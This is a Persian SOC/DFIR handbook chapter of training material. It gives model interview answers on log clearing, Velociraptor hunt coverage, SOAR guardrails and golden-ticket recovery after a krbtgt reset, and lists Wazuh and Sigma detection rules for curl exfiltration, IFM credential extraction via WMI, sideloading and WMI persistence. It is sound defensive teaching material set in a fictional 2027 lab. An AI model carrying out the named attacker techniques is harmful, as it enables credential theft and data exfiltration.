این‌که منابع مستقل evidence را بشناسی و «نبود داده در SIEM» را با «نبود فعالیت» یکی نگیری.

**پاسخ ضعیف**

«log پاک شده، evidence نداریم، reimage.»
ضعیف است چون evidence موجود را نمی‌بیند، persistence ای را که بعد از پاک کردن ساخته شده از دست می‌دهد، و با reimage شواهد را نابود می‌کند.

**سؤال بعدی محتمل**

«اگر agent ‏backlog را نخواند، چطور جلویش را می‌گیری؟»
جواب کوتاه : `only-future-events` را برای channel های مهم `no` می‌کنم، روی snapshot تست می‌کنم، و یک rule همبستگی می‌گذارم که «پاک کردن log و توقف agent روی یک host» را level 15 کند.

---

### مصاحبه‌ی 3 : ‏hunt با «4 از 4» [L2/L3]

**پاسخ نمونه**

اول می‌پرسم مخرج چه بود. «4 از 4» یعنی 4 client که hunt را گرفتند، نه همه‌ی host هایی که باید بررسی می‌شدند.
‏Velociraptor ‏hunt را به client ای می‌دهد که در دوره‌ی فعال بودن hunt آنلاین شود. host ای که در کل دوره خاموش بوده، هیچ‌وقت hunt را نمی‌گیرد.
‏timeline host ‏alert‌دار را از SIEM می‌سازم : اگر عفونت قبل از hunt است، گزارش غلط بود، نه این‌که عفونت تازه باشد.
‏host را isolate می‌کنم و playbook را اجرا می‌کنم.
به board اصلاحیه می‌دهم، همان روز، با عدد پوشش واقعی.
گزارش بعدی : جدول پوشش (AD، agent ‏SIEM، client ‏Velociraptor، flow ‏hunt)، و hunt بسته نمی‌شود تا هر host یا flow دارد یا صریحاً «پوشش‌داده‌نشده» است. hunt زنده را با retro-hunt در SIEM ترکیب می‌کنم.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که بدانی هر نتیجه‌ی منفی یک مخرج دارد و گزارش مدیریتی بدون مخرج گمراه‌کننده است.

**پاسخ ضعیف**

«احتمالاً عفونت تازه است، چون hunt تمیز بود.»
ضعیف است چون به ابزار اعتماد کرده بدون این‌که بپرسد ابزار چه چیزی را دید.

**سؤال بعدی محتمل**

«برای host هایی که client ندارند چه می‌کنی؟»
جواب کوتاه : در جدول «فقط SIEM» علامت می‌زنم، retro-hunt روی archives می‌زنم، و برای سرورهای مهم یا client نصب می‌کنم یا یک collection دستی برنامه‌ریزی می‌کنم.

---

### مصاحبه‌ی 4 : ‏SOAR و Exchange [L3]

**پاسخ نمونه**

اول اتوماسیون را متوقف می‌کنم تا isolation دیگری رخ ندهد.
بعد سرور را برمی‌گردانم : از کنسول، اول state و log را جمع می‌کنم، بعد اسکریپت آزادسازی، بعد تأیید mail flow.
‏alert اصلی را جدا triage می‌کنم. احتمالاً یک ابزار دوکاربردی در یک change تأییدشده بود.
بعد می‌پرسم چرا هیچ guardrail ای نگه نداشت : regex، فهرست protected، تأیید انسانی، RBAC، محل اسکریپت، guard روی endpoint. هر کدام با چه change ای برداشته شد؟
اصلاح طراحی : هر پیش‌فرض fail-closed. فایل دارایی خالی یا کهنه یعنی «هیچ containment ای»، نه «همه normal». timeout تأیید یعنی deny. یک فهرست protected ثابت مستقل از CMDB. سرورها در workflow جدا با تأیید دو نفره.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که بدانی اتوماسیون پاسخ blast radius دارد، و guardrail‌ها باید مستقل و fail-closed باشند.

**پاسخ ضعیف**

«alert درست بود، پس SOAR کار درستی کرد. فقط باید EX01 را به فهرست اضافه کنیم.»
ضعیف است چون فقط نشانه را درست می‌کند. فردا یک CSV خالی سرور دیگری را isolate می‌کند.

**سؤال بعدی محتمل**

«پس شب‌ها که on-call نداریم، containment نکنیم؟»
جواب کوتاه : برای ایستگاه‌ها با guardrail سالم بله. برای سرورها نه. هزینه‌ی چند ساعت تأخیر روی یک ایستگاه کمتر از قطع یک سرویس حیاتی است. اگر شب containment سرور لازم است، باید on-call باشد.

---

### مصاحبه‌ی 5 : ‏golden ticket بعد از reset [L3]

**پاسخ نمونه**

اول ادعای «reset کردیم» را از منبع اصلی چک می‌کنم : KVNO ‏krbtgt روی همه‌ی DC ها، metadata ‏`unicodePwd`، و log اسکریپت reset.
‏krbtgt دو key نگه می‌دارد. با یک reset، key قبلی (همان key دزدیده‌شده) هنوز معتبر است. اگر KVNO فقط یک بار بالا رفته، golden ticket کاملاً ممکن است.
نشانه‌های ticket را جمع می‌کنم : 4769 بدون 4768، عمر و encryption غیرعادی در klist، ticket داخل session کاربر دیگر.
‏host ها را قرنطینه می‌کنم و memory می‌گیرم.
قبل از reset دوم : replication سالم، KVNO یکسان روی DC ها، نبود DCSync بعد از reset اول.
بعد reset دوم. اگر DCSync بعد از reset اول دیدم، بعد از عمر ticket یک reset سوم.
‏golden ticket یعنی کل AD رفته است : حساب‌های سرویس و کامپیوتر (silver ticket)، DSRM، و persistence دیگر.
درباره‌ی کاربران : reset دوم پنج هفته بعد از اول تقریباً بی‌اثر است. ticket های عادی با key ‏reset اول امضا شده‌اند و آن key به «قبلی» تبدیل می‌شود و معتبر می‌ماند.

**مصاحبه‌گر واقعاً چه می‌سنجد**

این‌که مکانیزم تاریخچه‌ی key در krbtgt را بفهمی، «انجام‌شده» را با شاهد بسنجی، و پیامد golden ticket را تا انتها ببینی.

**پاسخ ضعیف**

«reset کرده‌ایم، پس احتمالاً باگ sensor است.» یا «فوراً دو بار پشت سر هم reset می‌کنیم.»
اولی حمله را نادیده می‌گیرد. دومی همه‌ی کاربران را بی‌دلیل قطع می‌کند و اگر replication خراب باشد DC ها را ناهمگام می‌کند.

**سؤال بعدی محتمل**

«غیرفعال کردن حساب admin کافی نیست؟»
جواب کوتاه : نه. مهاجم با key ‏krbtgt برای هر حساب واقعی دیگری ticket می‌سازد. فقط reset دوم key را باطل می‌کند.

---

## افزوده‌ها

**افزوده** : ستون «WHAT LIED» در قالب تحویل و امتیاز.
دلیل : دام مشترک هر 12 ticket یک ابزار یا وضعیت «سبز» است. اگر این ستون اجباری نباشد، تمرین به حل alert تبدیل می‌شود و درس اصلی L3 گم می‌شود.

**افزوده** : ‏`L3-10-wazuh-rules.xml`، بازه‌ی 104000 تا 104099.
دلیل : بخش detection هر پاسخ باید قابل اجرا باشد.
‏rule‌ها : 104000 تا 104002 ‏(sshd-session)، 104010 (پاک کردن log و توقف agent)، 104020 تا 104022 (curl و IFM)، 104030 ‏(sideloading)، 104040 تا 104042 ‏(WMI)، 104050 و 104051 ‏(SOAR)، 104060 و 104061 ‏(GPO)، 104070 و 104071 (golden ticket).
فایل CDB لازم : `etc/lists/l310-dormant-admins` (حساب‌های admin در مرخصی یا غیرفعال، کلید با حروف کوچک). نمونه در سرآیند فایل rule است.
نصب : فایل را در `/var/ossec/etc/rules/` بگذار، CDB را در `ossec.conf` زیر `<ruleset>` معرفی کن، `systemctl restart wazuh-manager`، و هر rule را با `/var/ossec/bin/wazuh-logtest` و نمونه‌های سرآیند فایل تست کن.
‏parent همه‌ی rule ها در سرآیند فایل آمده و چند تای آن‌ها قطعی نیست.

**افزوده** : ‏`L3-10-sigma-rules.yml`.
دلیل : منطق‌هایی که در Wazuh مستقیم نوشته نمی‌شوند یا برای backtest روی archives لازم‌اند : hunt اصلاح‌شده‌ی T-2303 با `|re` و `(?i)`، ‏curl آپلود، ‏IFM از راه WMI، ‏sideloading، و WMI consumer.
‏id ها به‌شکل `d3b10a10-3100-4c10-9a10-3101000000NN`.

**افزوده** : ‏`L3-10-check-sigma-fields.py`.
دلیل : ‏T-2303. فیلد بی‌mapping بدون خطا از sigma-cli عبور کرد.
اجرا روی SRV-LNX01، در repo ‏detections : `python3 L3-10-check-sigma-fields.py --pipeline pipelines/L3-02-pysigma-wazuh-pipeline.yml rules/`. خروجی : هر rule و فیلدی که در mapping نیست. کد خروج 1 اگر چیزی پیدا شد، تا CI fail شود. تأیید : روی کپی E2 در T-2303 باید `ScriptBlockText` را گزارش کند.

**افزوده** : ‏`L3-10-hunt-coverage.vql`.
دلیل : ‏T-2308. هر hunt یک مخرج می‌خواهد.
اجرا : در notebook ‏VR01، مقدار `HuntId` را عوض کن. خروجی : هر client با وضعیت flow (یا «NO FLOW»)، last_seen و این‌که در دوره‌ی hunt آنلاین بوده یا نه.

**افزوده** : ‏`L3-10-Get-WmiPersistence.ps1`.
دلیل : ‏T-2307. جمع‌آوری فقط‌خواندنی filter، consumer و binding در `root\subscription`، با علامت‌گذاری consumer های پیش‌فرض Windows.
اجرا روی host مشکوک، elevated : `.\L3-10-Get-WmiPersistence.ps1 -OutDir C:\IR\T-2307`. تأیید : روی WS01 تمیز باید فقط `SCM Event Log Consumer` را با برچسب `default` نشان دهد.

**افزوده** : ‏`L3-10-Test-KrbtgtResetState.ps1`.
دلیل : ‏T-2312. وضعیت reset باید هر روز از منبع اصلی خوانده شود، نه از change ticket.
اجرا روی یک DC، با حساب Tier 0 : `.\L3-10-Test-KrbtgtResetState.ps1 -StateFile C:\ProgramData\L309IR\krbtgt-state.json`. فقط می‌خواند. KVNO و PasswordLastSet را روی همه‌ی DC های قابل نوشتن مقایسه می‌کند و state file ‏L3-09 را می‌خواند.

**افزوده** : برگه‌ی امتیاز `L3-10-scoring-sheet.md`.
دلیل : دروازه‌ی L3 در syllabus معیار 80 درصد دارد.

**افزوده** : پیشنهاد اصلاح برای فصل‌های قبلی، بدون تغییر آن فصل‌ها.
‏L3-01، `L3-01-hunt-stack.py` : گزینه‌ای برای حذف یک بازه‌ی tainted از baseline، و فهرست never-allowlist برای parent های WmiPrvSE، wsmprovhost و services.exe (T-2301).
‏L3-02، pipeline : mapping برای `ScriptBlockText`، `ImageLoaded`، `Signed`، `QueryName` و `DestinationIp`، و شرط logsource برای `ps_script`، `image_load` و `wmi_event` (T-2303). در CI : ‏`L3-10-check-sigma-fields.py`، و fail برای هر rule با level 0 که در inventory نیست (T-2307).
‏L3-02، retire ‏103110 : یک قدم «چه scope ای را هنوز لازم داریم؟» به فرایند retire اضافه شود. scope کوچک‌تر بهتر از retire کامل است (T-2305).
‏L3-03، rule ‏103340 : ‏parent ‏61607 برای Sysmon 7 در فصل L3-03 «INFERRED» علامت خورده است. با `grep` روی ruleset تأیید کن. ‏ADS آن یک خط triage لازم دارد : «موضوع، DLL است، نه EXE» (T-2306).
‏L3-07 : هر پیش‌فرض glue و Shuffle fail-closed باشد. glue تعداد ردیف‌های دارایی را log کند (T-2310).
‏L3-08 : ‏rule های سلامت 103800 و 103801 فقط DC01 و EX01 را دارند. یک check سلامت برای «سند بدون decoder به تفکیک program_name» اضافه شود (T-2302).
‏L3-09 : شرط بستن change ‏krbtgt : ‏`Reset2` غیر null در state file و KVNO برابر `KvnoBefore + 2` روی همه‌ی DC ها، نه اسکرین‌شات (T-2312). و اسکریپت reset در فاز Reset2 خودش `repadmin /replsummary` را چک کند، نه فقط در فاز Check. و `L3-09-Test-RestoredDC.ps1` بخشی از بسته‌ای باشد که به مشتری داده می‌شود (T-2311).
ناسازگاری‌های کوچکی که در فصل‌های قبل دیدم و این فصل به آن‌ها تکیه نکرده : چند روز هفته در L3-03 با تاریخ جور نیست؛ در L3-04 زمان alert ‏103420 قبل از beacon آمده؛ در L3-03 نام پارامتر اسکریپت PowerShell یک جا `-Host` و جای دیگر `-TargetHost` است؛ L3-07 دو فهرست مجاز کمی متفاوت دارد. در بازنویسی آن فصل‌ها اصلاح شوند.

**افزوده** : بلوک پیشنهادی برای `HANDBOOK_STATE.md`.

```text
### L3-10
- Type: T-shoot, 12 tickets T-2301..T-2312, covers L3-01..L3-09. No new tools installed.
- Lab state assumed after INC-2027-012: WS01 agent 013, WS02 agent 014 (re-enrolled after rebuild 2027-09-18);
  accounts CORP\t0.n.amini (Tier 0, Protected Users), CORP\hd.ops (shared helpdesk, WS-LocalAdmins); it.admin disabled;
  Sysmon on EX01 since CHG-2027-079 (2027-10-18). People: r.navidi (junior T2), n.jafari (helpdesk).
- Per-ticket assumptions (not lab baseline): SRV-LNX01 on Ubuntu 26.04 only in T-2302 (CHG-2027-093);
  CorpInventory 2.0 service invsvc.exe + WMI subscription CorpInvHwWatch (CHG-2027-082); suppression rules 109001/109002 (T-2307 only);
  SOAR changes CHG-2027-081/085/088 (T-2310 only).
- Client D (new, T-2311/T-2312): clientd.internal (CLIENTD), D-DC01 10.40.0.10, D-DC02 10.40.0.11, D-FS01 10.40.0.20,
  D-SIEM1 10.40.0.50, D-VR1 10.40.0.45, D-WS001..180 10.40.10.0/24, contract ENG-D-2027-01 from 2027-11-01;
  malicious GPO {9A2F6C11-4E7B-4D21-8C3A-71F05B2E9D40}; krbtgt Reset1 2027-12-07T15:02:18Z, Reset2 pending.
- Versions: Wazuh 4.14.11, SO 2.4.211, Sysmon 15.21/4.91, Velociraptor 0.77.4, sigma-cli 4.1.2/pySigma 2.4.0, ATT&CK v20.1.
- Rule IDs: Wazuh 104000-104071 (L3-10 uses 104000-104099). Sigma ids d3b10a10-3100-4c10-9a10-3101000000NN. CDB list l310-dormant-admins.
- Files: L3-10-l3-hunt-dfir-tickets.md, L3-10-wazuh-rules.xml, L3-10-sigma-rules.yml, L3-10-check-sigma-fields.py,
  L3-10-hunt-coverage.vql, L3-10-Get-WmiPersistence.ps1, L3-10-Test-KrbtgtResetState.ps1, L3-10-scoring-sheet.md.
- Uncertain: see chapter section "جزئیات نامطمئن" (sshd-session decoder, only-future-events default, Sysmon 7/19-21 parents, hunt_flows, GPP immediate task reapply).
```

**افزوده** : مقایسه با baseline.
این prompt بررسی baseline نخواسته بود. نسخه‌های این فصل همان نسخه‌های فصل‌های قبل‌اند و تغییری ندادم.
دو نکته‌ی دیده‌شده : مستند Microsoft برای reset ‏krbtgt فاصله‌ی 10 ساعت را می‌گوید و CISA «بیشتر از عمر تنظیم‌شده‌ی ticket» را. اسکریپت L3-09 با 10.5 ساعت با هر دو سازگار است. و مستند فعلی Wazuh پیش‌فرض `only-future-events` را `yes` می‌گوید، در حالی که مستند قدیمی 2.1 رفتار دیگری را توصیف می‌کرد. T-2304 به نسخه‌ی فعلی تکیه دارد.

---

## منابع بررسی‌شده

| منبع | چه چیزی را تأیید کرد |
|---|---|
| ‏[CISA CM0050 : Reset KRBTGT Password Twice](https://www.cisa.gov/eviction-strategies-tool/info-countermeasures/CM0050) | ‏reset دوگانه به خاطر تاریخچه‌ی دو رمز، تأیید سلامت replication قبل از reset |
| ‏[Microsoft Learn : AD Forest Recovery, Reset the krbtgt password](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/ad-forest-recovery-resetting-the-krbtgt-password) | دو reset با فاصله‌ی 10 ساعت، نگه داشتن دو رمز آخر |
| ‏[Microsoft Tech Community : FAQs from the field on krbtgt reset](https://techcommunity.microsoft.com/blog/coreinfrastructureandsecurityblog/faqs-from-the-field-on-krbtgt-reset/2367838) | ‏reset دوم ticket های امضاشده با رمز قبلی را باطل می‌کند. reset فقط بخشی از ریکاوری است |
| ‏[Velociraptor : Hunting (GUI)](https://docs.velociraptor.app/docs/gui/hunting/) و [Hunting](https://docs.velociraptor.app/docs/hunting/) | ‏hunt به client های تازه در دوره‌ی فعال داده می‌شود، بعد از expiry نه، و هر client یک بار |
| ‏[Velociraptor VQL : hunt()](https://docs.velociraptor.app/vql_reference/server/hunt) | تعیین expiry در ساخت hunt |
| ‏[Wazuh : localfile، نسخه‌ی 4.11](https://documentation.wazuh.com/4.11/user-manual/reference/ossec-conf/localfile.html) و [نسخه‌ی 2.1](https://documentation.wazuh.com/2.1/user-manual/reference/ossec-conf/localfile.html) | گزینه‌ی `only-future-events`، پیش‌فرض yes در مستندهای جدید، و رفتار متفاوت در مستند قدیمی |
| ‏[Elastic : Sysmon Event ID 19, 20, 21](https://www.elastic.co/docs/reference/security/prebuilt-rules/audit_policies/windows/sysmon_eventid19_20_21_wmi_event) | سه event و یک عنصر `WmiEvent` در config |
| ‏[darkoperator : Sysmon 6.10 tracking of permanent WMI events](https://www.darkoperator.com/blog/2017/10/15/sysinternals-sysmon-610-tracking-of-permanent-wmi-events) و [Sysmon Community Guide : WMI events](https://techbrunch.github.io/WebSysmonCommunityGuide/WMI-events) | فیلدهای filter، consumer و binding |
| ‏[Splunk : WMI Permanent Event Subscription - Sysmon](https://github.com/splunk/security_content/blob/develop/detections/endpoint/wmi_permanent_event_subscription___sysmon.yml) | ‏detection بر پایه‌ی Sysmon 19 تا 21 و نگاشت T1546.003 |
| ‏[Microsoft KB5008380](https://support.microsoft.com/en-us/help/5008380) و [Netwrix : PACRequestorEnforcement](https://netwrix.com/en/resources/blog/pacrequestorenforcement-and-kerberos-authentication/) | ‏PAC_REQUESTOR و PAC_ATTRIBUTES_INFO در TGT، حالت enforcement |
| ‏[Microsoft Learn : Event 1102](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-1102) | ‏1102 برای پاک شدن Security log با نام حساب |
| ‏[FreeBSD bug 288849](https://bugs.freebsd.org/bugzilla/show_bug.cgi?id=288849) و [FreeBSD review D49116](https://reviews.freebsd.org/D49116) | جدا شدن `sshd-session` در OpenSSH 9.8 و شکستن parse ‏log در fail2ban |
| ‏[Debian fail2ban patch update-ssh-9.8](https://sources.debian.org/src/fail2ban/1.1.0-8/debian/patches/update-ssh-9.8.diff) | الگوی `sshd(?:-session)?` |
| فصل‌های L1-03، L1-07، L2-02، L2-06، L2-11 و L3-01 تا L3-09 همین handbook | نام‌ها، آدرس‌ها، rule ID ها و level ها، اسکریپت‌های L1-07 و L3-09، پرونده‌ی INC-2027-012 |

---

## جزئیات نامطمئن

این‌ها را در lab یا مستند رسمی چک کن.

1. این‌که decoder ‏sshd در ruleset ‏Wazuh 4.14.11 نام `sshd-session` را می‌شناسد یا نه. جست‌وجو مستند Wazuh درباره‌ی آن پیدا نکرد. T-2302 فرض می‌کند نمی‌شناسد. با `grep -rn "sshd-session" /var/ossec/ruleset/decoders/` چک کن.
2. این‌که یک rule بدون `if_sid` و فقط با `<program_name>` در Wazuh برای eventی که decoder ندارد ارزیابی می‌شود (rule های 104000 تا 104002). با wazuh-logtest تست کن.
3. نسخه‌ی OpenSSH در Ubuntu 26.04 (فرض : بعد از 9.8).
4. ‏ID ‏rule های built-in ‏Wazuh برای 1102، برای «agent started» و شکل پیام 504. در T-2304 به‌شکل «built-in» آمده‌اند.
5. پیش‌فرض و رفتار دقیق `only-future-events` در agent ‏4.14.11 برای eventchannel، و این‌که بعد از restart از کجا ادامه می‌دهد.
6. ‏parent ID های Sysmon در ruleset : 61607 یا عدد دیگر برای Sysmon 7، و 61647 تا 61649 برای 19 تا 21 (L1-07 این‌ها را از ruleset خوانده). نام group ‏`sysmon_event7`.
7. ‏parent برای consumer نوع CommandLine : ‏WmiPrvSE (طبق L1-07) یا scrcons. در lab با یک consumer بی‌خطر تست کن.
8. نام plugin ‏`hunt_flows` و ستون‌های آن در Velociraptor 0.77.4. شکل client ID ها ساختگی است.
9. رفتار Velociraptor برای client ای که در کل دوره‌ی hunt خاموش است : مستند می‌گوید بعد از expiry، client تازه hunt را نمی‌گیرد. client قدیمی که بعد از expiry برمی‌گردد هم همین‌طور است، ولی صریحاً در مستند ندیدم.
10. پیش‌فرض یک هفته برای expiry ‏hunt در GUI. فقط در منبع غیررسمی و L3-04 آمده.
11. ستون‌های خروجی `Windows.Persistence.PermanentWMIEvents`.
12. این‌که pySigma یا sigma-cli 4.1.2 فیلد بی‌mapping را بدون خطا عبور می‌دهد. در بعضی backend ها خطا یا هشدار است.
13. گزینه‌ی `case_insensitive` برای wildcard و رفتار backend ‏OpenSearch در pySigma. و `ignore_above` برای فیلد scriptBlockText در template ‏Wazuh.
14. ‏CLSID های `ScheduledTasks.xml` و `ImmediateTaskV2`، و این‌که GPP یک immediate task را روی host ای که قبلاً اجرایش کرده دوباره اجرا می‌کند یا نه (گزینه‌ی «Apply once and do not reapply»).
15. فاصله‌ی دقیق refresh ‏GPO و اعمال در restart بعد از join.
16. کد خطای Kerberos بعد از reset دوم برای ticket با key قدیمی (فرض : 0x1F، rule ‏102613).
17. بررسی دوباره‌ی حساب توسط KDC برای TGT های قدیمی‌تر از حدود 20 دقیقه، و اثر disable روی یک TGT جعلی.
18. این‌که `TargetDomainName` به‌شکل FQDN با حروف کوچک در 4624، ردپای ابزارهای جعل ticket است. همه‌ی ابزارها این را ندارند و نسخه‌های جدید ممکن است اصلاحش کرده باشند.
19. مقدار اولیه‌ی `msDS-KeyVersionNumber` برای krbtgt و version ‏`unicodePwd` در repadmin. E3 در T-2312 ساده شده است.
20. دیده شدن kvno بخش رمزشده‌ی TGT در Wireshark برای TGS-REQ.
21. مقدارهای `approved_via` در glue ‏L3-07. «auto-night-timeout» ساختگی و مال سناریوی T-2310 است.
22. وضعیت WMIC در Windows 11 24H2 در 2027 (L1-07 : حذف کامل از preview اوت 2026، طبق KB5067470).
23. ‏ID ها در ATT&CK v20.1 : ‏T1484.001، T1546.003، T1048.002، T1560، T1070.004، T1027.006، T1036.004، T1558.001، T1550.003 با همین شماره و جایگاه. و نگاشت T1685 و T1685.005 که این handbook از L2-02 به کار برده.
24. پشتیبانی `negate="yes"` روی `<field>` در 4.14 (BASE-03 از آن استفاده کرده، ولی در lab تست نشده).

